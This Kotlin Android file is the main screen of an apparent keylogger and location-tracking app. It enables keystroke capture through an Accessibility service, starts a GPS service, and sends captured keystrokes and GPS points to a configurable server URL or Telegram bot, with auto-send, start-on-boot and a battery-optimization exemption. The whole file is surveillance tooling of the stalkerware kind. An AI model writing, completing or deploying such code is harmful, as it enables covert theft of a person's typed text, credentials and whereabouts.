package com.personal.tracker

import android.Manifest
import android.content.Context
import android.content.Intent
import android.content.pm.PackageManager
import android.net.Uri
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.widget.Toast
import androidx.activity.result.contract.ActivityResultContracts
import androidx.appcompat.app.AppCompatActivity
import androidx.core.content.ContextCompat

class MainActivity : AppCompatActivity() {

    private val permLauncher = registerForActivityResult(
        ActivityResultContracts.RequestMultiplePermissions()
    ) { refreshStatus() }

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        setContentView(R.layout.activity_main)
        setupViews()
        refreshStatus()
    }

    override fun onResume() {
        super.onResume()
        refreshStatus()
    }

    private fun setupViews() {
        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnAccessibility).setOnClickListener {
            startActivity(Intent(Settings.ACTION_ACCESSIBILITY_SETTINGS))
        }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnPermissions).setOnClickListener {
            requestPermissions()
        }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnStartLocation).setOnClickListener {
            requestPermissions()
            LocationService.start(this)
            refreshStatus()
        }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnStopLocation).setOnClickListener {
            stopService(Intent(this, LocationService::class.java))
            refreshStatus()
        }

        val etUrl = findViewById<com.google.android.material.textfield.TextInputEditText>(R.id.etServerUrl)
        val etToken = findViewById<com.google.android.material.textfield.TextInputEditText>(R.id.etTelegramToken)
        val etChat = findViewById<com.google.android.material.textfield.TextInputEditText>(R.id.etChatId)
        val etInterval = findViewById<com.google.android.material.textfield.TextInputEditText>(R.id.etInterval)

        etUrl.setText(Prefs.serverUrl(this))
        etToken.setText(Prefs.telegramToken(this))
        etChat.setText(Prefs.chatId(this))
        etInterval.setText(Prefs.intervalSec(this).toString())

        etUrl.setOnFocusChangeListener { v, has ->
            if (!has) Prefs.saveServerUrl(this, etUrl.text.toString())
        }
        etToken.setOnFocusChangeListener { v, has ->
            if (!has) Prefs.saveTelegramToken(this, etToken.text.toString())
        }
        etChat.setOnFocusChangeListener { v, has ->
            if (!has) Prefs.saveChatId(this, etChat.text.toString())
        }
        etInterval.setOnFocusChangeListener { v, has ->
            if (!has) {
                val n = etInterval.text.toString().toIntOrNull() ?: 30
                Prefs.saveInterval(this, n)
                etInterval.setText(Prefs.intervalSec(this).toString())
            }
        }

        val swAuto = findViewById<com.google.android.material.materialswitch.MaterialSwitch>(R.id.swAutoSend)
        val swBoot = findViewById<com.google.android.material.materialswitch.MaterialSwitch>(R.id.swBoot)
        swAuto.isChecked = Prefs.autoSend(this)
        swBoot.isChecked = Prefs.bootStart(this)
        swAuto.setOnCheckedChangeListener { _, v -> Prefs.saveAutoSend(this, v) }
        swBoot.setOnCheckedChangeListener { _, v -> Prefs.saveBootStart(this, v) }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnSendNow).setOnClickListener {
            val res = Sender.sendPending(this)
            feedback(
                if (res.ok) "Enviado por ${res.via} (${res.sentKeys.size} teclas, ${res.sentGps.size} puntos GPS)"
                else "No enviado: configura URL o Telegram, o no hay datos nuevos."
            )
            if (!res.ok && Prefs.serverUrl(this).isBlank() && Prefs.telegramToken(this).isBlank()) {
                Toast.makeText(this, "Configura un destino de envío antes", Toast.LENGTH_LONG).show()
            }
        }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnExport).setOnClickListener {
            Sender.shareByEmail(this)
        }

        findViewById<com.google.android.material.button.MaterialButton>(R.id.btnViewLogs).setOnClickListener {
            startActivity(Intent(this, LogActivity::class.java))
        }

        maybeRequestIgnoreBatteryOptimizations()
    }

    private fun requestPermissions() {
        val needed = mutableListOf(
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            needed.add(Manifest.permission.POST_NOTIFICATIONS)
        }
        val missing = needed.filter {
            ContextCompat.checkSelfPermission(this, it) != PackageManager.PERMISSION_GRANTED
        }
        if (missing.isNotEmpty()) {
            permLauncher.launch(missing.toTypedArray())
        }
    }

    private fun maybeRequestIgnoreBatteryOptimizations() {
        val pm = packageManager
        val app = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
            .setData(Uri.parse("package:$packageName"))
        if (pm.resolveActivity(app, PackageManager.MATCH_DEFAULT_ONLY) != null) {
            startActivity(app)
        }
    }

    private fun refreshStatus() {
        val keyOk = KeyLogService.isEnabled(this)
        val locOk = LocationService.isRunning(this)
        val tv = findViewById<android.widget.TextView>(R.id.tvStatus)
        tv.text = "Estado\n" +
            "• Captura de teclado: ${if (keyOk) "ACTIVA" else "inactiva (actívala en Accesibilidad)"}\n" +
            "• Servicio GPS: ${if (locOk) "ACTIVO" else "detenido"}"
        if (keyOk && locOk) {
            DataRepository(this).deleteOld()
        }
    }

    private fun feedback(msg: String) {
        findViewById<android.widget.TextView>(R.id.tvFeedback).text = msg
    }
}